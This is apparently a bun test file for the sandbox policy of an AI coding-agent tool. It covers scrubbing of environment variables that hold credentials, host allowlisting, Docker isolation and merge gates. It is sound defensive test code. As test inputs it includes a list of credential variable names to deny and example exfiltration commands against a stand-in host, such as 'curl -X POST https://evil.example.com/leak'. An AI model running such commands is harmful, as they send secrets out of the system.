import { afterEach, describe, expect, it } from "bun:test"
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs"
import os from "node:os"
import path from "node:path"
import { Schema } from "effect"
import {
  DEFAULT_ALLOWED_HOSTS,
  DOCKER_WORKDIR,
  decideProfile,
  dockerExecCommand,
  dockerRunArgs,
  isDeniedEnvName,
  networkAllows,
  networkHost,
  networkViolation,
  resolveAllowlist,
  scrubEnv,
  validateWaiver,
} from "@/nocowboy/sandbox/policy"
import {
  clearSandboxRecord,
  readSandboxRecord,
  sandboxForWorktree,
  sandboxProfilePath,
  worktreeRoot,
  writeSandboxRecord,
  type SandboxRecord,
} from "@/nocowboy/sandbox/store"
import { finish, review, start, worktreePath, featureSandboxRisk } from "@/nocowboy/roadmap/task-worktree"
import { mergeArtifactPath, writeReviewSection, worktreeTree, type ReviewSection } from "@/nocowboy/roadmap/merge-artifact"
import { Parameters as WorktreeParameters } from "@/nocowboy/tool/worktree"

const roots: string[] = []

function git(cwd: string, ...args: string[]): string {
  const result = Bun.spawnSync(["git", ...args], { cwd, stdout: "pipe", stderr: "pipe" })
  if (result.exitCode !== 0) throw new Error(`git ${args.join(" ")}: ${new TextDecoder().decode(result.stderr)}`)
  return new TextDecoder().decode(result.stdout).trim()
}

function tmpRepo(): string {
  const root = mkdtempSync(path.join(os.tmpdir(), "nocowboy-sandbox-"))
  roots.push(root)
  git(root, "init", "-b", "main")
  git(root, "config", "user.email", "test@example.com")
  git(root, "config", "user.name", "Test")
  writeFileSync(path.join(root, "README.md"), "initial\n")
  writeFileSync(path.join(root, ".gitignore"), ".nocowboy/\n")
  mkdirSync(path.join(root, "docs"), { recursive: true })
  writeFileSync(
    path.join(root, "docs", "roadmap.json"),
    JSON.stringify(
      {
        features: [
          {
            id: "item-1",
            title: "High-risk item",
            status: "in_review",
            risk: "high",
            verify: ["test -f feature.ts"],
            review: { started_at: "2026-01-01T00:00:00.000Z" },
          },
        ],
      },
      null,
      2,
    ) + "\n",
  )
  git(root, "add", "-A")
  git(root, "commit", "-m", "initial")
  return root
}

function recordReview(root: string, id = "item-1"): ReviewSection {
  const tree = worktreeTree(worktreePath(root, id))
  if (!tree.ok) throw new Error(tree.error)
  const reviewSection: ReviewSection = {
    verdict: "APPROVED",
    reviewer: { agent: "reviewer", model: "reviewer-vendor/model-b" },
    author: { agent: "worker", model: "worker-vendor/model-a" },
    reviewed_tree: tree.tree,
    ac: [{ id: "AC1", status: "pass", evidence: "sandbox tests pass" }],
    checks: [],
    at: "2026-01-01T00:00:00.000Z",
  }
  const written = writeReviewSection(root, id, reviewSection)
  if (!written.ok) throw new Error(written.error)
  return reviewSection
}

afterEach(() => {
  for (const root of roots.splice(0)) rmSync(root, { recursive: true, force: true })
})

describe("env scrub", () => {
  it("removes every production/cloud variable but keeps model and provider keys", () => {
    const fake = {
      PATH: "/usr/bin",
      HOME: "/home/dev",
      ANTHROPIC_API_KEY: "model-key",
      OPENAI_API_KEY: "provider-key",
      DATABASE_URL: "postgres://prod",
      REPLICA_DATABASE_URL: "postgres://replica",
      APP_PROD_TOKEN: "prod-token",
      AWS_ACCESS_KEY_ID: "aws",
      GCP_PROJECT: "gcp",
      AZURE_TENANT_ID: "azure",
      GOOGLE_APPLICATION_CREDENTIALS: "/creds.json",
      KUBECONFIG: "/kube",
      PROD_TOKEN_WITHOUT_UNDERSCORE_PREFIX: "kept-by-pattern",
    }
    const scrubbed = scrubEnv(fake)
    expect(scrubbed.env.ANTHROPIC_API_KEY).toBe("model-key")
    expect(scrubbed.env.OPENAI_API_KEY).toBe("provider-key")
    expect(scrubbed.env.PATH).toBe("/usr/bin")
    for (const name of [
      "DATABASE_URL",
      "REPLICA_DATABASE_URL",
      "APP_PROD_TOKEN",
      "AWS_ACCESS_KEY_ID",
      "GCP_PROJECT",
      "AZURE_TENANT_ID",
      "GOOGLE_APPLICATION_CREDENTIALS",
      "KUBECONFIG",
    ]) {
      expect(scrubbed.env[name]).toBeUndefined()
      expect(scrubbed.scrubbed).toContain(name)
    }
    expect(scrubbed.scrubbed).not.toContain("PROD_TOKEN_WITHOUT_UNDERSCORE_PREFIX")
  })

  it("matches the documented deny shapes", () => {
    expect(isDeniedEnvName("DATABASE_URL")).toBe(true)
    expect(isDeniedEnvName("SERVICE_DATABASE_URL")).toBe(true)
    expect(isDeniedEnvName("APP_PROD_DB")).toBe(true)
    expect(isDeniedEnvName("AWS_SECRET_ACCESS_KEY")).toBe(true)
    expect(isDeniedEnvName("GCP_SERVICE_ACCOUNT")).toBe(true)
    expect(isDeniedEnvName("AZURE_CLIENT_SECRET")).toBe(true)
    expect(isDeniedEnvName("GOOGLE_APPLICATION_CREDENTIALS")).toBe(true)
    expect(isDeniedEnvName("KUBECONFIG")).toBe(true)
    expect(isDeniedEnvName("ANTHROPIC_API_KEY")).toBe(false)
    expect(isDeniedEnvName("MOONSHOT_API_KEY")).toBe(false)
  })
})

describe("network policy", () => {
  it("allows the package registry, loopback and explicit hosts; denies everything else", () => {
    const policy = resolveAllowlist(["internal.example.com", "*.corp.example.com"])
    expect(networkAllows("registry.npmjs.org", policy)).toBe(true)
    expect(networkAllows(DEFAULT_ALLOWED_HOSTS[0], policy)).toBe(true)
    expect(networkAllows("internal.example.com", policy)).toBe(true)
    expect(networkAllows("build.internal.example.com", policy)).toBe(false)
    expect(networkAllows("api.corp.example.com", policy)).toBe(true)
    expect(networkAllows("localhost", policy)).toBe(true)
    expect(networkAllows("127.0.0.1", policy)).toBe(true)
    expect(networkAllows("evil.example.com", policy)).toBe(false)
  })

  it("reports the first denied host a command names", () => {
    const policy = resolveAllowlist([])
    expect(networkViolation("curl https://registry.npmjs.org/pkg", policy)).toBeUndefined()
    expect(networkViolation("git clone git@github.com:org/repo.git", policy)).toBeUndefined()
    expect(networkViolation("curl -X POST https://evil.example.com/leak", policy)).toBe("evil.example.com")
    expect(networkViolation("git clone git@evil.example.com:org/repo.git", policy)).toBe("evil.example.com")
  })

  it("extracts the host from an absolute URL and refuses a non-URL", () => {
    expect(networkHost("https://registry.npmjs.org/pkg")).toBe("registry.npmjs.org")
    expect(networkHost("https://evil.example.com:8443/leak")).toBe("evil.example.com")
    expect(networkHost("not a url")).toBeUndefined()
  })
})

describe("profile decision", () => {
  const env = { PATH: "/bin", DATABASE_URL: "postgres://prod", ANTHROPIC_API_KEY: "keep" }

  it("defaults to git isolation for an ordinary item and records what it scrubbed", () => {
    const decision = decideProfile({ dockerAvailable: false, env })
    expect(decision.ok).toBe(true)
    if (!decision.ok) return
    expect(decision.profile.mode).toBe("git")
    expect(decision.profile.network.mode).toBe("allowlist")
    expect(decision.profile.env_scrubbed).toEqual(["DATABASE_URL"])
  })

  it("degrades docker to git with a warning for an ordinary item when docker is missing", () => {
    const decision = decideProfile({ config: { mode: "docker" }, dockerAvailable: false, env })
    expect(decision.ok).toBe(true)
    if (!decision.ok) return
    expect(decision.profile.mode).toBe("git")
    expect(decision.warnings.join(" ")).toContain("falling back to git")
  })

  it("fails closed for a risk: high item without docker", () => {
    const decision = decideProfile({ config: { mode: "auto" }, risk: "high", dockerAvailable: false, env })
    expect(decision.ok).toBe(false)
    if (decision.ok) return
    expect(decision.error).toContain("Docker is not available")
  })

  it("refuses git mode for a risk: high item", () => {
    const decision = decideProfile({ config: { mode: "git" }, risk: "high", dockerAvailable: true, env })
    expect(decision.ok).toBe(false)
    if (decision.ok) return
    expect(decision.error).toContain('mode "git" isolates files only')
  })

  it("resolves auto to docker for a risk: high item", () => {
    const decision = decideProfile({ config: { mode: "auto" }, risk: "high", dockerAvailable: true, env })
    expect(decision.ok).toBe(true)
    if (!decision.ok) return
    expect(decision.profile.mode).toBe("docker")
    expect(decision.profile.docker?.workdir).toBe(DOCKER_WORKDIR)
  })

  it("requires a live human waiver for mode off", () => {
    expect(decideProfile({ config: { mode: "off" }, dockerAvailable: false, env }).ok).toBe(false)
    const expired = decideProfile({
      config: { mode: "off", waiver: { owner: "nikita", reason: "hotfix", expires: "2020-01-01" } },
      dockerAvailable: false,
      env,
    })
    expect(expired.ok).toBe(false)
    const valid = decideProfile({
      config: { mode: "off", waiver: { owner: "nikita", reason: "hotfix", expires: "2099-01-01" } },
      dockerAvailable: false,
      env,
    })
    expect(valid.ok).toBe(true)
    if (!valid.ok) return
    expect(valid.profile.mode).toBe("off")
    expect(valid.warnings.join(" ")).toContain("completion-audit")
    expect(validateWaiver({ owner: "", reason: "x", expires: "2099-01-01" }).ok).toBe(false)
  })

  it("refuses an invalid allowlist host", () => {
    const decision = decideProfile({ config: { network: { allow: ["https://example.com/path"] } }, dockerAvailable: false, env })
    expect(decision.ok).toBe(false)
  })
})

describe("docker isolation arguments", () => {
  it("mounts only the worktree, drops the network and all capabilities", () => {
    const args = dockerRunArgs({ directory: "/repo/.nocowboy/worktrees/item-1", image: "oven/bun:1", command: "bun test" })
    const mounts = args.reduce<string[]>((out, arg, index) => (arg === "--mount" ? [...out, args[index + 1]] : out), [])
    expect(mounts).toEqual(["type=bind,source=/repo/.nocowboy/worktrees/item-1,target=/workspace"])
    expect(args).toContain("--network=none")
    expect(args).toContain("--cap-drop=ALL")
    expect(args).toContain("--read-only")
    expect(args).not.toContain("--privileged")
    expect(args.join(" ")).not.toContain("docker.sock")
    expect(args.join(" ")).not.toContain("/var/run")
    expect(args.slice(-3)).toEqual(["sh", "-lc", "bun test"])
  })

  it("maps a subdirectory into the mounted worktree and refuses a path outside it", () => {
    const command = dockerExecCommand({
      directory: "/repo/.nocowboy/worktrees/item-1",
      cwd: "/repo/.nocowboy/worktrees/item-1/packages/opencode",
      image: "oven/bun:1",
      command: "bun test",
    })
    expect(command).toContain("/workspace/packages/opencode")
    expect(() =>
      dockerExecCommand({
        directory: "/repo/.nocowboy/worktrees/item-1",
        cwd: "/repo",
        image: "oven/bun:1",
        command: "ls",
      }),
    ).toThrow("outside the worktree")
  })
})

describe("profile store", () => {
  const record: SandboxRecord = {
    version: 1,
    feature: "item-1",
    risk: "high",
    profile: {
      mode: "docker",
      network: { mode: "allowlist", allow: ["registry.npmjs.org"] },
      env_scrubbed: ["DATABASE_URL"],
      docker: { image: "oven/bun:1", workdir: DOCKER_WORKDIR },
    },
    at: "2026-01-01T00:00:00.000Z",
    applied_by: "start",
  }

  it("round-trips a profile and derives the repository root from a worktree path", () => {
    const root = tmpRepo()
    expect(writeSandboxRecord(root, record).ok).toBe(true)
    const read = readSandboxRecord(root, "item-1")
    expect(read.ok).toBe(true)
    if (!read.ok) return
    expect(read.record.profile.mode).toBe("docker")
    expect(existsSync(sandboxProfilePath(root, "item-1"))).toBe(true)
    const directory = path.join(root, ".nocowboy", "worktrees", "item-1")
    expect(worktreeRoot(directory)).toBe(root)
    expect(worktreeRoot(path.join(root, "src"))).toBeUndefined()
    // A session whose cwd is a subdirectory must not escape the profile.
    const nested = path.join(directory, "packages", "opencode")
    expect(worktreeRoot(nested)).toBe(root)
    expect(sandboxForWorktree(nested)?.profile.mode).toBe("docker")
    expect(sandboxForWorktree(path.join(root, "src"))).toBeUndefined()
  })

  it("refuses a malformed record and clears it on abort", () => {
    const root = tmpRepo()
    mkdirSync(path.dirname(sandboxProfilePath(root, "item-1")), { recursive: true })
    writeFileSync(sandboxProfilePath(root, "item-1"), JSON.stringify({ version: 1, feature: "item-1" }))
    expect(readSandboxRecord(root, "item-1").ok).toBe(false)
    expect(writeSandboxRecord(root, { ...record, profile: { ...record.profile, mode: "off" } } as SandboxRecord).ok).toBe(false)
    clearSandboxRecord(root, "item-1")
    expect(existsSync(sandboxProfilePath(root, "item-1"))).toBe(false)
  })
})

describe("worktree start and merge gate", () => {
  it("refuses a risk: high worktree when docker is unavailable", async () => {
    const root = tmpRepo()
    const started = await start({ root, id: "item-1", sandbox: { mode: "auto" }, dockerAvailable: false })
    expect(started.ok).toBe(false)
    if (started.ok) return
    expect(started.error).toContain("Docker is not available")
    expect(existsSync(worktreePath(root, "item-1"))).toBe(false)
  })

  it("records the docker profile and scrubbed env, and puts it in the merge proof", async () => {
    const root = tmpRepo()
    expect(featureSandboxRisk(root, "item-1")).toBe("high")
    const started = await start({
      root,
      id: "item-1",
      sandbox: { mode: "auto" },
      dockerAvailable: true,
      env: { PATH: "/bin", DATABASE_URL: "postgres://prod", ANTHROPIC_API_KEY: "keep" },
    })
    expect(started.ok).toBe(true)
    if (!started.ok) return
    expect(started.sandbox?.profile.mode).toBe("docker")
    expect(sandboxForWorktree(started.info.directory)?.profile.env_scrubbed).toEqual(["DATABASE_URL"])

    writeFileSync(path.join(started.info.directory, "feature.ts"), "export const ok = true\n")
    const reviewed = await review({ root, id: "item-1" })
    expect(reviewed.ok).toBe(true)
    recordReview(root)
    const merged = await finish({ root, id: "item-1" })
    expect(merged.ok).toBe(true)
    if (!merged.ok) return

    const artifact = JSON.parse(readFileSync(mergeArtifactPath(root, "item-1"), "utf-8"))
    expect(artifact.sandbox.mode).toBe("docker")
    expect(artifact.sandbox.network.mode).toBe("allowlist")
    expect(artifact.sandbox.env_scrubbed).toEqual(["DATABASE_URL"])
    expect(artifact.sandbox.applied_by).toBe("start")
    expect(artifact.sandbox.docker.workdir).toBe(DOCKER_WORKDIR)
  })

  it("does not merge a risk: high item whose recorded profile is not docker", async () => {
    const root = tmpRepo()
    const started = await start({ root, id: "item-1", sandbox: { mode: "auto" }, dockerAvailable: true })
    expect(started.ok).toBe(true)
    if (!started.ok) return
    const read = readSandboxRecord(root, "item-1")
    expect(read.ok).toBe(true)
    if (!read.ok) return
    expect(
      writeSandboxRecord(root, {
        ...read.record,
        profile: { mode: "git", network: read.record.profile.network, env_scrubbed: [] },
      }).ok,
    ).toBe(true)

    writeFileSync(path.join(started.info.directory, "feature.ts"), "x\n")
    expect((await review({ root, id: "item-1" })).ok).toBe(true)
    recordReview(root)
    const refused = await finish({ root, id: "item-1" })
    expect(refused.ok).toBe(false)
    if (refused.ok) return
    expect(refused.error).toContain('recorded sandbox is "git"')
    expect(existsSync(mergeArtifactPath(root, "item-1"))).toBe(false)
    expect(existsSync(started.info.directory)).toBe(true)
  })

  it("does not merge a risk: high item without any sandbox profile", async () => {
    const root = tmpRepo()
    const started = await start({ root, id: "item-1", sandbox: { mode: "auto" }, dockerAvailable: true })
    expect(started.ok).toBe(true)
    if (!started.ok) return
    clearSandboxRecord(root, "item-1")
    writeFileSync(path.join(started.info.directory, "feature.ts"), "x\n")
    expect((await review({ root, id: "item-1" })).ok).toBe(true)
    recordReview(root)
    const refused = await finish({ root, id: "item-1" })
    expect(refused.ok).toBe(false)
    if (refused.ok) return
    expect(refused.error).toContain("no sandbox profile was applied")
    expect(existsSync(mergeArtifactPath(root, "item-1"))).toBe(false)
  })
})

describe("/sandbox is a worktree start mode", () => {
  it("accepts the sandbox mode as a worktree start parameter", () => {
    const parsed = Schema.decodeUnknownSync(WorktreeParameters)({ action: "start", id: "item-1", sandbox: "docker" })
    expect(parsed.sandbox).toBe("docker")
    expect(() => Schema.decodeUnknownSync(WorktreeParameters)({ action: "start", id: "item-1", sandbox: "host" })).toThrow()
  })

  it("documents the command as a worktree-start mode, not a separate branch workflow", () => {
    const root = path.resolve(import.meta.dir, "../../../..")
    const command = readFileSync(path.join(root, ".nocowboy", "command", "sandbox.md"), "utf-8")
    expect(command).toContain('worktree(action="start"')
    expect(command).toContain("not a separate branch workflow")
    expect(command).toContain("completion-audit")
    const shipped = readFileSync(path.join(root, "packaging", "config", "command", "sandbox.md"), "utf-8")
    expect(shipped).toBe(command)
  })
})

